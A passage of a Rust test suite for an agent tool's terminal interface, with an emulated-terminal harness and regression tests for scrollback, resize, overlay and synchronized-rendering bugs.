            SPARE_WRITES.with(|w| w.lock().unwrap().clear());
            Harness {
                screen: Screen::new(backend, spare).unwrap().with_notify(method),
                emulator,
                erased,
                trace,
                writes,
                height,
            }
        }

        pub fn height(&self) -> u16 {
            self.height
        }

        /// Resizes the emulated terminal, as a window or pane resize does.
        pub fn resize(&mut self, width: u16, height: u16) {
            self.emulator
                .lock()
                .unwrap()
                .set_size(nz(height), nz(width));
            self.height = height;
        }

        /// Renders once and returns what reached the writer, one entry per `write` call.
        pub fn writes_of(&mut self, app: &mut App) -> Vec<Vec<u8>> {
            self.writes.lock().unwrap().clear();
            self.screen.render(app).unwrap();
            mem::take(&mut *self.writes.lock().unwrap())
        }

        /// Writes that reached the stand-ins made by this thread's harnesses.
        pub fn spare_writes(&self) -> usize {
            SPARE_WRITES.with(|w| w.lock().unwrap().len())
        }

        /// Renders once, returning the screen before the frame, after it, and after each
        /// escape sequence of it.
        pub fn pieces_of(&mut self, app: &mut App) -> (Vec<String>, Vec<Vec<String>>) {
            let before = self.real();
            *self.trace.lock().unwrap() = Some(Vec::new());
            self.screen.render(app).unwrap();
            let pieces = self.trace.lock().unwrap().take().unwrap();
            (before, pieces)
        }

        /// The emulator's visible rows, trailing blanks trimmed.
        pub fn real(&self) -> Vec<String> {
            let parser = self.emulator.lock().unwrap();
            let screen = parser.screen();
            screen
                .rows(0, screen.size().1.get())
                .map(|r| r.trim_end().to_string())
                .collect()
        }

        /// Every row that has left the visible screen, oldest first, trailing blanks trimmed.
        pub fn scrollback(&self) -> Vec<String> {
            let mut parser = self.emulator.lock().unwrap();
            let rows = usize::from(self.height);
            let mut out = Vec::new();
            let mut offset = 0;
            loop {
                offset += rows;
                parser.screen_mut().set_scrollback(offset);
                let reached = parser.screen().scrollback();
                let screen = parser.screen();
                let page: Vec<String> = screen
                    .rows(0, screen.size().1.get())
                    .map(|r| r.trim_end().to_string())
                    .collect();
                let new = reached.saturating_sub(offset - rows);
                out.splice(0..0, page[..new.min(rows)].to_vec());
                if reached < offset {
                    break;
                }
            }
            parser.screen_mut().set_scrollback(0);
            out
        }

        /// The emulator's cursor.
        pub fn cursor(&self) -> Position {
            let (row, col) = self.emulator.lock().unwrap().screen().cursor_position();
            Position::new(col, row)
        }

        /// Writes `text` over a row as a stale live row, leaving ratatui unaware of it.
        pub fn paint(&mut self, row: u16, text: &str) {
            let bytes = format!("\x1b7\x1b[{};1H\x1b[2K{text}\x1b8", row + 1);
            self.emulator.lock().unwrap().process(bytes.as_bytes());
        }

        pub fn render_unchecked(&mut self, app: &mut App) {
            self.screen.render(app).unwrap();
        }

        /// ratatui's idea of the rows: blank above the viewport, its buffer below.
        fn model(&mut self, app: &App) -> Vec<String> {
            let area = self.screen.area();
            let mut drawn = Terminal::new(TestBackend::new(area.width, area.height)).unwrap();
            drawn
                .draw(|frame| {
                    view::draw(frame, app, area.height + area.top());
                })
                .unwrap();
            let mut all = vec![String::new(); usize::from(area.top())];
            all.extend(
                rows(drawn.backend().buffer())
                    .into_iter()
                    .map(|r| r.trim_end().to_string()),
            );
            all
        }

        /// Renders, then checks the emulator against ratatui's model and the input box's
        /// place above the status row.
        pub fn render(&mut self, app: &mut App, what: &str) {
            self.screen.render(app).unwrap();
            assert!(
                !self.erased.load(std::sync::atomic::Ordering::Relaxed),
                "{what}: the screen was erased from its top-left corner"
            );
            let area = self.screen.area();
            let model = self.model(app);
            let real = self.real();
            let top = usize::from(area.top());
            let ctx = || {
                format!(
                    "{what} ({}x{})\nmodel:\n{}\nreal:\n{}",
                    area.width,
                    self.height,
                    model.join("\n"),
                    real.join("\n")
                )
            };
            assert_eq!(area.bottom(), self.height, "{}", ctx());
            assert_eq!(real[top..], model[top..], "{}", ctx());
            let h = usize::from(self.height);
            let box_top = &real[h - 4];
            assert!(box_top.contains("message ·"), "{}", ctx());
            assert!(real[h - 3].starts_with('│'), "{}", ctx());
            assert!(
                real[h - 2].starts_with('└') || real[h - 2].starts_with('╰'),
                "{}",
                ctx()
            );
        }
    }
}

fn started(app: &mut App, n: usize) {
    app.on_event(SessionEvent::ToolCall {
        id: format!("t{n}"),
        tool: "shell".into(),
        args: serde_json::json!({ "command": format!("sleep {} # a long argument", 20 + n) }),
    });
}

fn finished(app: &mut App, n: usize) {
    finished_with(app, n, "done");
}

fn finished_with(app: &mut App, n: usize, text: &str) {
    app.on_event(SessionEvent::ToolResult {
        id: format!("t{n}"),
        tool: "shell".into(),
        success: true,
        text: text.into(),
    });
}

/// Fills the terminal's history, starts `calls` tool calls (one render each, or in one batch)
/// and finishes them in order or reversed, checking every frame against the emulator.
fn live_rows_scenario(width: u16, height: u16, calls: usize, batch: bool, reversed: bool) {
    let mut harness = emulated::Harness::new(width, height);
    let mut app = app();
    for i in 0..usize::from(height) + 4 {
        app.transcript.notice(format!("note {i}"));
        harness.render(&mut app, "filling");
    }
    if batch {
        (0..calls).for_each(|n| started(&mut app, n));
        harness.render(&mut app, "batch start");
    } else {
        for n in 0..calls {
            started(&mut app, n);
            harness.render(&mut app, &format!("start {n}"));
        }
    }
    let mut order: Vec<usize> = (0..calls).collect();
    if reversed {
        order.reverse();
    }
    for n in order {
        finished(&mut app, n);
        harness.render(&mut app, &format!("finish {n}"));
    }
}

/// A terminal that ignores the one-row scroll region ratatui uses scrolls the whole screen,
/// so the row a settled line is drawn over still holds the live row last painted there.
#[test]
fn issue_217_settled_lines_keep_no_stale_live_row_text() {
    for height in 6..=12 {
        let mut harness = emulated::Harness::new(60, height);
        let mut app = app();
        for i in 0..usize::from(height) + 4 {
            app.transcript.notice(format!("note {i}"));
            harness.render(&mut app, "filling");
        }
        for n in 0..usize::from(height) {
            started(&mut app, n);
            harness.render(&mut app, &format!("start {n}"));
        }
        // One row per call, so the live area's rows are the ones the stale text is painted on.
        for n in 0..usize::from(height) {
            finished_with(&mut app, n, "");
            harness.render(&mut app, &format!("finish {n}"));
        }
        for row in 0..height - 4 {
            harness.paint(row, &format!("STALE LIVE ROW {row} {}", "x".repeat(30)));
        }
        for i in 0..usize::from(height) {
            app.transcript.notice(format!("short {i}"));
        }
        harness.render_unchecked(&mut app);
        let history = harness.scrollback();
        let stale: Vec<_> = history
            .iter()
            .filter(|r| {
                let short = r
                    .strip_prefix("· short ")
                    .is_some_and(|n| n.parse::<u8>().is_ok());
                !(short
                    || r.starts_with("· note ")
                    || (r.starts_with("• shell sleep ")
                        && (r.ends_with(" …") || r.ends_with(" ✓"))))
            })
            .collect();
        assert!(stale.is_empty(), "height {height}: {stale:?}");
    }
}

/// What a frame's check observed: whether the live area resized and whether lines were
/// committed with the viewport at the top of the screen.
struct Frame {
    resized: bool,
    committed_at_top: bool,
}

/// The frames of a session that grows and shrinks the live area while settled lines are
/// committed with the viewport at the top of the screen: for each, the app, the harness and
/// what changed.
fn frames(
    harness: &mut emulated::Harness,
    app: &mut App,
    mut check: impl FnMut(&mut emulated::Harness, &mut App) -> Frame,
) -> (usize, usize) {
    let height = usize::from(harness.height());
    let (mut resized, mut committed) = (0, 0);
    let mut count = |frame: Frame| {
        resized += usize::from(frame.resized);
        committed += usize::from(frame.committed_at_top);
    };
    for i in 0..height + 4 {
        app.transcript.notice(format!("note {i}"));
        count(check(harness, app));
    }
    for n in 0..3 {
        started(app, n);
        count(check(harness, app));
    }
    for n in 0..3 {
        finished(app, n);
        count(check(harness, app));
    }
    app.transcript.clear();
    app.transcript.notice(String::from("fresh"));
    count(check(harness, app));
    let (tx, _rx) = oneshot::channel();
    app.begin_approval(approval_request("ls"), tx);
    count(check(harness, app));
    app.approval = None;
    count(check(harness, app));
    for i in 0..3 {
        app.transcript.notice(format!("late {i}"));
        count(check(harness, app));
    }
    (resized, committed)
}

/// The change a render made to the live area: its height and whether lines were committed
/// while the viewport sat in the top two rows.
fn rendered(harness: &mut emulated::Harness, render: impl FnOnce(&mut emulated::Harness)) -> Frame {
    let (height, top) = (harness.screen.height, harness.screen.area().y);
    let history = harness.scrollback().len();
    render(harness);
    Frame {
        resized: harness.screen.height != height,
        committed_at_top: top <= 1 && harness.scrollback().len() > history,
    }
}

/// A frame that reaches the terminal in several writes is painted in several steps by a
/// terminal that does not honor the synchronized-update markers.
#[test]
fn issue_220_every_frame_is_one_write_wrapped_in_the_sync_markers() {
    let mut harness = emulated::Harness::new(40, 10);
    let mut app = app();
    let (resized, committed) = frames(&mut harness, &mut app, |harness, app| {
        rendered(harness, |harness| {
            let writes = harness.writes_of(app);
            assert_eq!(writes.len(), 1, "{writes:?}");
            let frame = String::from_utf8_lossy(&writes[0]).into_owned();
            assert!(frame.starts_with("\x1b[?2026h"), "{frame:?}");
            assert!(frame.ends_with("\x1b[?2026l"), "{frame:?}");
        })
    });
    assert!(
        resized > 0 && committed > 0,
        "{resized} resized, {committed} committed"
    );
    assert_eq!(harness.spare_writes(), 0);
}

/// Whether `now` is `before` with the rows between its first and last difference scrolled
/// up or down, the rows the scroll exposes left blank.
fn is_scroll_of(before: &[String], now: &[String]) -> bool {
    let differing: Vec<usize> = (0..now.len()).filter(|&r| now[r] != before[r]).collect();
    let (Some(&first), Some(&last)) = (differing.first(), differing.last()) else {
        return false;
    };
    let region = first..last + 1;
    (1..region.len()).any(|k| {
        let up = region.clone().all(|r| {
            now[r]
                == before
                    .get(r + k)
                    .filter(|_| r + k < region.end)
                    .map_or("", |s| s)
        });
        let down = region.clone().all(|r| {
            now[r]
                == r.checked_sub(k)
                    .filter(|&from| from >= region.start)
                    .map_or("", |from| before[from].as_str())
        });
        up || down
    })
}

#[test]
fn a_pending_approval_appends_the_notification_after_the_frame_once() {
    let mut harness = emulated::Harness::notifying(40, 10, NotifyMethod::Osc9);
    let mut app = app();
    harness.writes_of(&mut app);
    let (tx, _rx) = oneshot::channel();
    app.begin_approval(approval_request("ls"), tx);
    let writes = harness.writes_of(&mut app);
    assert_eq!(writes.len(), 1, "{writes:?}");
    let frame = String::from_utf8_lossy(&writes[0]).into_owned();
    assert!(
        frame.ends_with("\x1b[?2026l\x1b]9;Fontaine needs your approval\x07"),
        "{frame:?}"
    );
    let writes = harness.writes_of(&mut app);
    let frame = String::from_utf8_lossy(&writes[0]).into_owned();
    assert!(frame.ends_with("\x1b[?2026l"), "{frame:?}");
}

/// A row that holds text before a frame and after it must not go blank in between, or a
/// terminal that paints what it has read so far flashes. A terminal scroll exposes blank
/// rows that the same frame fills, which no write order avoids.
#[test]
fn issue_220_rows_that_keep_their_text_are_never_blanked_mid_frame() {
    let mut harness = emulated::Harness::new(40, 10);
    let mut app = app();
    let (resized, committed) = frames(&mut harness, &mut app, |harness, app| {
        rendered(harness, |harness| {
            let (before, pieces) = harness.pieces_of(app);
            let after = harness.real();
            let mut previous = &before;
            for (n, piece) in pieces.iter().enumerate() {
                for row in 0..before.len() {
                    let kept = !before[row].is_empty() && !after[row].is_empty();
                    if kept && piece[row].is_empty() && !previous[row].is_empty() {
                        assert!(
                            is_scroll_of(previous, piece),
                            "row {row} blanked by piece {n} of {}\nbefore:\n{}\nafter:\n{}",
                            pieces.len(),
                            before.join("\n"),
                            after.join("\n")
                        );
                    }
                }
                previous = piece;
            }
        })
    });
    assert!(
        resized > 0 && committed > 0,
        "{resized} resized, {committed} committed"
    );
}

fn press_key(app: &mut App, code: KeyCode) {
    app.handle_input(crate::Input::Key(KeyEvent::new(code, KeyModifiers::NONE)));
}

/// Rows of the live area's chrome that must never reach the terminal's history.
fn chrome_in_history(harness: &emulated::Harness) -> Vec<String> {
    harness
        .scrollback()
        .into_iter()
        .filter(|r| {
            r.contains("message ·")
                || r.contains(" commands ")
                || r.starts_with("Tasks ")
                || r.contains("Enter run")
                || r.contains("manual")
                || r.contains("Working…")
        })
        .collect()
}

/// The `/` menu opens, narrows and stays open while tool rows are live and extra notices
/// are committed under it.
fn popup_scenario(
    width: u16,
    height: u16,
    todos: bool,
    extra_notices: usize,
    resizes: &[(u16, u16)],
) {
    let mut harness = emulated::Harness::new(width, height);
    let mut app = app();
    let what = |s: &str| format!("{s} from {width}x{height} todos={todos}");
    for i in 0..usize::from(height) + 4 {
        app.transcript.notice(format!("note {i}"));
        harness.render(&mut app, &what("filling"));
    }
    app.running = true;
    if todos {
        app.todos.set_items(
            (0..7)
                .map(|n| fontaine_sdk::tools::todo::TodoItem {
                    content: format!("task {n}"),
                    status: fontaine_sdk::tools::todo::TodoStatus::Completed,
                })
                .collect(),
        );
    }
    started(&mut app, 0);
    harness.render(&mut app, &what("start"));
    finished_with(&mut app, 0, "row a\nrow b\nGATE_DONE\n[exit code 0]");
    harness.render(&mut app, &what("finish"));
    for c in "/guardian-enable".chars() {
        press_key(&mut app, KeyCode::Char(c));
        harness.render(&mut app, &what(&format!("typed {c}")));
        let leaked = chrome_in_history(&harness);
        assert!(leaked.is_empty(), "{}: {leaked:?}", what("typing"));
    }
    for n in 0..extra_notices {
        app.transcript
            .notice("a turn is running; wait for it or press Esc to interrupt");
        harness.render(&mut app, &what(&format!("notice {n}")));
        let leaked = chrome_in_history(&harness);
        assert!(leaked.is_empty(), "{}: {leaked:?}", what("notice"));
    }
    started(&mut app, 1);
    harness.render(&mut app, &what("next call"));
    for &(w, h) in resizes {
        harness.resize(w, h);
        harness.render(&mut app, &what(&format!("resized to {w}x{h}")));
        let leaked = chrome_in_history(&harness);
        assert!(
            leaked.is_empty(),
            "{}: {leaked:?}",
            what(&format!("{w}x{h}"))
        );
        let seen = [harness.scrollback(), harness.real()].concat();
        for n in 0..usize::from(height) + 4 {
            let note = format!("· note {n}");
            let count = seen.iter().filter(|r| **r == note).count();
            assert_eq!(count, 1, "{note} after {w}x{h}: {seen:?}");
        }
    }
    press_key(&mut app, KeyCode::Esc);
    harness.render(&mut app, &what("menu closed"));
    app.input.take();
    harness.render(&mut app, &what("input cleared"));
    finished(&mut app, 1);
    harness.render(&mut app, &what("next call done"));
    let leaked = chrome_in_history(&harness);
    assert!(leaked.is_empty(), "{}: {leaked:?}", what("end"));
}

/// A resize used to let ratatui erase the screen from its top-left corner (or the whole
/// screen, when narrower), which tmux answers by moving every visible row, the live area
/// included, into its history, where it stayed as a stale copy under the redrawn one.
#[test]
fn issue_279_a_resize_leaves_no_copy_of_the_live_area_in_history() {
    for (width, height) in [(80, 30), (119, 30), (59, 12), (40, 10)] {
        for resizes in [
            [(width, height - 4)],
            [(width, height + 4)],
            [(width / 2, height)],
            [(width + 20, height)],
            [(width - 1, height - 2)],
        ] {
            popup_scenario(width, height, true, 2, &resizes);
        }
    }
    popup_scenario(119, 30, true, 2, &[(59, 30), (58, 30), (119, 20)]);
}

/// The `/` menu, live tool rows and committed notices at a fixed size, which on its own
/// does not duplicate the live area: `cargo test -p fontaine-tui -- --ignored issue_279_sweep`.
#[test]
#[ignore]
fn issue_279_sweep() {
    for height in 6..=30 {
        for width in (40..=100).step_by(3) {
            for todos in [false, true] {
                popup_scenario(width, height, todos, 2, &[]);
            }
        }
    }
}

#[test]
fn the_spinner_row_appearing_and_going_leaves_no_chrome_in_history() {
    for (width, height) in [(80, 24), (59, 12), (119, 30)] {
        let mut harness = emulated::Harness::new(width, height);
        let mut app = app();
        let what = |s: &str| format!("{s} from {width}x{height}");
        for i in 0..usize::from(height) + 4 {
            app.transcript.notice(format!("note {i}"));
            harness.render(&mut app, &what("filling"));
        }
        app.set_running(true);
        started(&mut app, 0);
        for frame in 0..12 {
            app.spinner_frame = frame;
            harness.render(&mut app, &what(&format!("frame {frame}")));
            let leaked = chrome_in_history(&harness);
            assert!(leaked.is_empty(), "{}: {leaked:?}", what("spinning"));
        }
        for (w, h) in [(width - 7, height), (width, height - 4), (width, height)] {
            harness.resize(w, h);
            app.spinner_frame += 1;
            harness.render(&mut app, &what(&format!("resized to {w}x{h}")));
            let leaked = chrome_in_history(&harness);
            assert!(leaked.is_empty(), "{}: {leaked:?}", what("resized"));
        }
        finished_with(&mut app, 0, "done");
        app.set_running(false);
        harness.render(&mut app, &what("stopped"));
        let leaked = chrome_in_history(&harness);
        assert!(leaked.is_empty(), "{}: {leaked:?}", what("stopped"));
    }
}

#[test]
fn issue_217_live_tool_rows_stay_above_the_prompt_box() {
    for calls in 1..=3 {
        for batch in [false, true] {
            for reversed in [false, true] {
                live_rows_scenario(40, 10, calls, batch, reversed);
            }
        }
    }
}

#[test]
fn issue_217_strided_matrix() {
    for height in (6..=24).step_by(4) {
        for width in (20..=80).step_by(10) {
            for calls in 1..=3 {
                live_rows_scenario(width, height, calls, false, false);
                live_rows_scenario(width, height, calls, true, true);
            }
        }
    }
}

/// The full local diagnostic: `cargo test -p fontaine-tui -- --ignored issue_217_full_sweep`.
#[test]
#[ignore]
fn issue_217_full_sweep() {
    for height in 6..=24 {
        for width in 20..=80 {
            for calls in 1..=4 {
                for batch in [false, true] {
                    for reversed in [false, true] {
                        live_rows_scenario(width, height, calls, batch, reversed);
                    }
                }
            }
        }
    }
}

#[test]
fn the_live_area_always_ends_on_the_bottom_row() {
    let mut screen = screen(30, 10);
    scripted(&mut screen, 10);
}

#[test]
fn committed_lines_stay_contiguous() {
    let mut screen = screen(30, 10);
    let notices = scripted(&mut screen, 10);
    let mut trimmed = above(&mut screen)
        .iter()
        .map(|r| r.trim_end().to_string())
        .collect::<Vec<_>>();
    let history = nonblank(everything(&screen));
    while trimmed.last().is_some_and(|r| r.is_empty()) {
        trimmed.pop();
    }
    assert!(trimmed.iter().all(|r| !r.is_empty()), "{trimmed:?}");
    let notes: Vec<String> = history
        .into_iter()
        .filter(|r| r.starts_with("· "))
        .collect();
    assert_eq!(notes, notices);
}

#[test]
fn a_taller_terminal_is_filled_on_the_next_render() {
    let mut screen = screen(30, 10);
    let mut app = app();
    screen.render(&mut app).unwrap();
    screen.terminal.backend_mut().resize(30, 16);
    screen.render(&mut app).unwrap();
    assert_eq!(screen.area().bottom(), 16);
}

#[test]
fn an_armed_anchor_answers_one_cursor_query() {
    let mut inner = TestBackend::new(10, 10);
    inner.set_cursor_position(Position::new(3, 4)).unwrap();
    let mut backend = Anchored::new(inner);
    assert_eq!(backend.get_cursor_position().unwrap(), Position::new(3, 4));
    backend.arm(Position::new(0, 7));
    assert_eq!(backend.get_cursor_position().unwrap(), Position::new(0, 7));
    assert_eq!(backend.get_cursor_position().unwrap(), Position::new(3, 4));
}

fn panel_row(n: usize) -> crate::agents_panel::PanelRow {
    crate::agents_panel::PanelRow {
        id: format!("agent-{n}"),
        name: format!("worker-{n}"),
        agent_type: "worker".into(),
        model: "m/x".into(),
        status: fontaine_sdk::agents::runner::ChildStatus::Done,
        tokens: 10,
        token_budget: None,
        cost_usd: None,
        cost_budget: None,
        unpriced_tokens: 0,
        estimated: false,
        depth: 1,
        writing: 0,
        context: None,
        idle: false,
        stopped_because: None,
    }
}

/// The reported blank chat: a tall agents panel pushes the transcript into scrollback, and
/// closing it used to leave the last messages above a padded viewport.
#[test]
fn issue_296_closing_a_tall_agents_panel_leaves_the_last_message_on_screen() {
    let mut screen = screen(40, 14);
    let mut app = app();
    for i in 0..12 {
        app.transcript.notice(format!("n{i}"));
    }
    screen.render(&mut app).unwrap();
    let mut panel = crate::agents_panel::AgentsPanel::new();
    panel.set_rows((1..=6).map(panel_row).collect());
    app.agents = Some(panel);
    screen.render(&mut app).unwrap();
    assert!(app.committed_under_overlay);
    assert!(
        !nonblank(rows(screen.backend().scrollback())).is_empty(),
        "the panel forced rows into scrollback"
    );
    app.handle_input(crate::Input::Key(KeyEvent::new(
        KeyCode::Esc,
        KeyModifiers::NONE,
    )));
    screen.render(&mut app).unwrap();
    let visible = rows(screen.backend().buffer());
    assert!(
        visible.iter().any(|row| row.contains("n11")),
        "the last message is on the visible rows: {visible:?}"
    );
    let all = nonblank(everything(&screen));
    for i in 0..12 {
        let text = format!("· n{i}");
        let count = all.iter().filter(|row| **row == text).count();
        assert_eq!(count, 1, "{text}: {all:?}");
    }
}

#[test]
fn closing_a_tall_transcript_view_leaves_the_last_message_on_screen() {
    let mut screen = screen(40, 14);
    let mut app = app();
    for i in 0..12 {
        app.transcript.notice(format!("n{i}"));
    }
    screen.render(&mut app).unwrap();
    app.handle_input(crate::Input::Key(KeyEvent::new(
        KeyCode::Char('o'),
        KeyModifiers::CONTROL,
    )));
    screen.render(&mut app).unwrap();
    let open = rows(screen.backend().buffer());
    assert!(
        open.iter().any(|row| row.contains("┌ transcript")),
        "{open:?}"
    );
    assert!(app.committed_under_overlay);
    app.handle_input(crate::Input::Key(KeyEvent::new(
        KeyCode::Esc,
        KeyModifiers::NONE,
    )));
    screen.render(&mut app).unwrap();
    let visible = rows(screen.backend().buffer());
    assert!(
        visible.iter().any(|row| row.contains("n11")),
        "the last message is on the visible rows: {visible:?}"
    );
    let all = nonblank(everything(&screen));
    for i in 0..12 {
        let text = format!("· n{i}");
        let count = all.iter().filter(|row| **row == text).count();
        assert_eq!(count, 1, "{text}: {all:?}");
    }
}

#[test]
fn the_agents_panel_shows_an_idle_agent_apart_from_done_and_lists_each_board_under_its_owner() {
    let mut screen = screen(80, 24);
    let mut app = app();
    let mut idle = panel_row(1);
    idle.idle = true;
    let done = panel_row(2);
    let mut panel = crate::agents_panel::AgentsPanel::new();
    panel.set_rows(vec![idle, done]);
    panel.set_board(vec![
        crate::agents_panel::BoardRow {
            board: "main".into(),
            id: "t1".into(),
            title: "write the parser".into(),
            status: "in_progress".into(),
            owner: Some("worker-1".into()),
            blocked_by: Vec::new(),
        },
        crate::agents_panel::BoardRow {
            board: "main".into(),
            id: "t2".into(),
            title: "write the\x1b[31m printer".into(),
            status: "pending".into(),
            owner: None,
            blocked_by: vec!["t1".into()],
        },
        crate::agents_panel::BoardRow {
            board: "worker-1".into(),
            id: "t3".into(),
            title: "review the parser".into(),
            status: "pending".into(),
            owner: None,
            blocked_by: Vec::new(),
        },
    ]);
    app.agents = Some(panel);
    screen.render(&mut app).unwrap();
    let shown = rows(screen.backend().buffer()).join("\n");
    let line_of = |needle: &str| {
        shown
            .lines()
            .find(|line| line.contains(needle))
            .unwrap_or_else(|| panic!("{needle} is not shown:\n{shown}"))
            .to_string()
    };
    assert!(
        line_of("worker-1 (agent-1)").contains("m/x idle"),
        "{shown}"
    );
    assert!(
        line_of("worker-2 (agent-2)").contains("m/x done"),
        "{shown}"
    );
    // Each owner gets its own heading, and every task sits under the heading of the
    // board that holds it.
    assert!(shown.contains("Board of main"), "{shown}");
    assert!(shown.contains("Board of worker-1"), "{shown}");
    assert!(line_of("t1 in_progress").contains("write the parser"));
    assert!(line_of("owner: worker-1").contains("owner: worker-1"));
    assert!(shown.contains("owner: nobody · blocked by t1"), "{shown}");
    assert!(!shown.contains('\x1b'), "task text cannot carry escapes");
    let main_at = shown.find("Board of main").unwrap();
    let worker_at = shown.find("Board of worker-1").unwrap();
    let t1_at = shown.find("t1 in_progress").unwrap();
    let t2_at = shown.find("t2 pending").unwrap();
    let t3_at = shown.find("t3 pending").unwrap();
    assert!(
        main_at < t1_at && t1_at < t2_at && t2_at < worker_at && worker_at < t3_at,
        "{shown}"
    );
}

#[test]
fn closing_a_panel_that_committed_nothing_keeps_the_screen() {
    let mut screen = screen(40, 14);
    let mut app = app();
    app.transcript.notice("only");
    screen.render(&mut app).unwrap();
    app.agents = Some(crate::agents_panel::AgentsPanel::new());
    screen.render(&mut app).unwrap();
    app.handle_input(crate::Input::Key(KeyEvent::new(
        KeyCode::Esc,
        KeyModifiers::NONE,
    )));
    assert!(!app.reprint);
}

fn tall_transcript(screen: &mut Screen<TestBackend>, app: &mut App) {
    for i in 0..12 {
        app.transcript.notice(format!("n{i}"));
    }
    screen.render(app).unwrap();
}

fn assert_each_note_once(screen: &Screen<TestBackend>) {
    let visible = rows(screen.backend().buffer());
    assert!(
        visible.iter().any(|row| row.contains("n11")),
        "the last message is on the visible rows: {visible:?}"
    );
    let all = nonblank(everything(screen));
    for i in 0..12 {
        let text = format!("· n{i}");
        let count = all.iter().filter(|row| **row == text).count();
        assert_eq!(count, 1, "{text}: {all:?}");
    }
}

fn ticket() -> crate::ticket_prompt::TicketPrompt {
    crate::ticket_prompt::TicketPrompt::new(
        "ticket-text".into(),
        "qr".repeat(40),
        "10 minutes".into(),
    )
}

#[test]
fn issue_740_closing_the_ticket_dialog_after_a_commit_leaves_the_last_message_on_screen() {
    let mut screen = screen(40, 14);
    let mut app = app();
    tall_transcript(&mut screen, &mut app);
    app.dialogs.begin(Dialog::Ticket(ticket()));
    screen.render(&mut app).unwrap();
    assert!(app.committed_under_overlay);
    app.dialogs.close(DialogKind::Ticket);
    screen.render(&mut app).unwrap();
    assert_each_note_once(&screen);
}

#[test]
fn issue_740_a_pairing_prompt_replacing_the_ticket_dialog_reprints_once_answered() {
    let mut screen = screen(40, 14);
    let mut app = app();
    tall_transcript(&mut screen, &mut app);
    app.dialogs.begin(Dialog::Ticket(ticket()));
    screen.render(&mut app).unwrap();
    app.dialogs.close(DialogKind::Ticket);
    app.dialogs
        .begin(Dialog::Pairing(crate::guardian_prompt::pairing(
            "node", "phone", None,
        )));
    screen.render(&mut app).unwrap();
    assert!(app.committed_under_overlay, "no gap to close yet");
    app.dialogs.close(DialogKind::Pairing);
    screen.render(&mut app).unwrap();
    assert_each_note_once(&screen);
}

#[test]
fn a_dialog_that_committed_nothing_does_not_reprint() {
    let mut screen = screen(40, 14);
    let mut app = app();
    app.transcript.notice("only");
    screen.render(&mut app).unwrap();
    app.dialogs
        .begin(Dialog::Pairing(crate::guardian_prompt::pairing(
            "node", "phone", None,
        )));
    screen.render(&mut app).unwrap();
    app.dialogs.close(DialogKind::Pairing);
    screen.render(&mut app).unwrap();
    assert!(!app.reprint);
    assert!(!app.committed_under_overlay);
}

#[test]
fn answering_an_approval_over_a_long_transcript_does_not_reprint() {
    let mut screen = screen(40, 14);
    let mut app = app();
    tall_transcript(&mut screen, &mut app);
    let (tx, _rx) = oneshot::channel();
    app.begin_approval(approval_request("ls"), tx);
    screen.render(&mut app).unwrap();
    assert!(!app.committed_under_overlay);
    assert!(
        !nonblank(rows(screen.backend().scrollback())).is_empty(),
        "the approval forced rows into scrollback"
    );
    app.approval = None;
    screen.render(&mut app).unwrap();
    assert!(!app.reprint);
}

/// Every row of `all` from the first containing `from` through the first containing `to`.
fn span<'a>(all: &'a [String], from: &str, to: &str) -> &'a [String] {
    let start = all
        .iter()
        .position(|row| row.contains(from))
        .unwrap_or_else(|| panic!("{from} is not shown:\n{}", all.join("\n")));
    let end = all
        .iter()
        .rposition(|row| row.contains(to))
        .unwrap_or_else(|| panic!("{to} is not shown:\n{}", all.join("\n")));
    &all[start..=end]
}

fn assert_no_empty_row(rows: &[String], what: &str) {
    assert!(
        rows.iter().all(|row| !row.trim().is_empty()),
        "{what}: an empty row sits inside the transcript:\n{}",
        rows.join("\n")
    );
}

fn everything_of(harness: &emulated::Harness) -> Vec<String> {
    let mut all = harness.scrollback();
    all.extend(harness.real());
    all
}

fn issue_990_scenario(width: u16, height: u16) {
    let mut harness = emulated::Harness::new(width, height);
    let mut app = app();
    for i in 0..60 {
        app.transcript.notice(format!("note {i}"));
        harness.render(&mut app, "filling");
    }
    app.set_running(true);
    app.on_event(SessionEvent::ToolCall {
        id: "a".into(),
        tool: "shell".into(),
        args: serde_json::json!({ "command": "make check" }),
    });
    harness.render(&mut app, "call");
    app.on_event(SessionEvent::ToolResult {
        id: "a".into(),
        tool: "shell".into(),
        success: true,
        text: "building\nlinking\n[exit code 0]".into(),
    });
    harness.render(&mut app, "result");
    let (tx, _rx) = oneshot::channel();
    app.begin_approval(diff_request(20), tx);
    harness.render(&mut app, "approval open");
    app.approval = None;
    harness.render(&mut app, "approval closed");
    let all = everything_of(&harness);
    assert_no_empty_row(
        span(&all, "note 0", "[exit code 0]"),
        "after the approval closed",
    );
    let scrolled = harness.scrollback().len();
    app.on_event(SessionEvent::AssistantDelta("the reply".into()));
    harness.render(&mut app, "reply");
    app.on_event(SessionEvent::ToolCall {
        id: "b".into(),
        tool: "agent".into(),
        args: serde_json::json!({ "prompt": "look around" }),
    });
    harness.render(&mut app, "agent call");
    let all = everything_of(&harness);
    let followed = span(&all, "note 0", "look around");
    assert_no_empty_row(followed, "after the reply and the agent call");
    assert!(
        followed.iter().any(|row| row.contains("the reply")),
        "{}",
        all.join("\n")
    );
    assert_eq!(
        harness.scrollback().len(),
        scrolled,
        "the padding was consumed, not scrolled"
    );
}

#[test]
fn issue_990_closing_an_approval_leaves_no_gap_in_the_transcript() {
    issue_990_scenario(80, 30);
    issue_990_scenario(100, 40);
}

#[test]
fn issue_990_shrinking_the_input_box_leaves_no_gap() {
    let mut harness = emulated::Harness::new(60, 20);
    let mut app = app();
    for i in 0..40 {
        app.transcript.notice(format!("note {i}"));
        harness.render(&mut app, "filling");
    }
    app.input.set_text("a\nb\nc\nd\ne");
    harness.render_unchecked(&mut app);
    app.input.set_text("");
    harness.render(&mut app, "input cleared");
    let all = everything_of(&harness);
    assert_no_empty_row(span(&all, "note 0", "note 39"), "after the input shrank");
}

#[test]
fn issue_990_a_rewind_leaves_no_gap() {
    let mut harness = emulated::Harness::new(60, 20);
    let mut app = app();
    for i in 0..40 {
        app.transcript.notice(format!("note {i}"));
        harness.render(&mut app, "filling");
    }
    assert!(!harness.scrollback().is_empty());
    app.input.set_text("a\nb\nc\nd\ne");
    harness.render_unchecked(&mut app);
    app.input.set_text("");
    app.transcript.clear();
    app.transcript.notice("after the rewind");
    harness.render(&mut app, "after the rewind");
    let all = everything_of(&harness);
    assert_no_empty_row(span(&all, "note 0", "after the rewind"), "after the rewind");
}

#[test]
fn closing_the_agents_panel_over_a_pending_approval_leaves_the_last_message_on_screen() {
    let mut screen = screen(40, 14);
    let mut app = app();
    tall_transcript(&mut screen, &mut app);
    let (tx, _rx) = oneshot::channel();
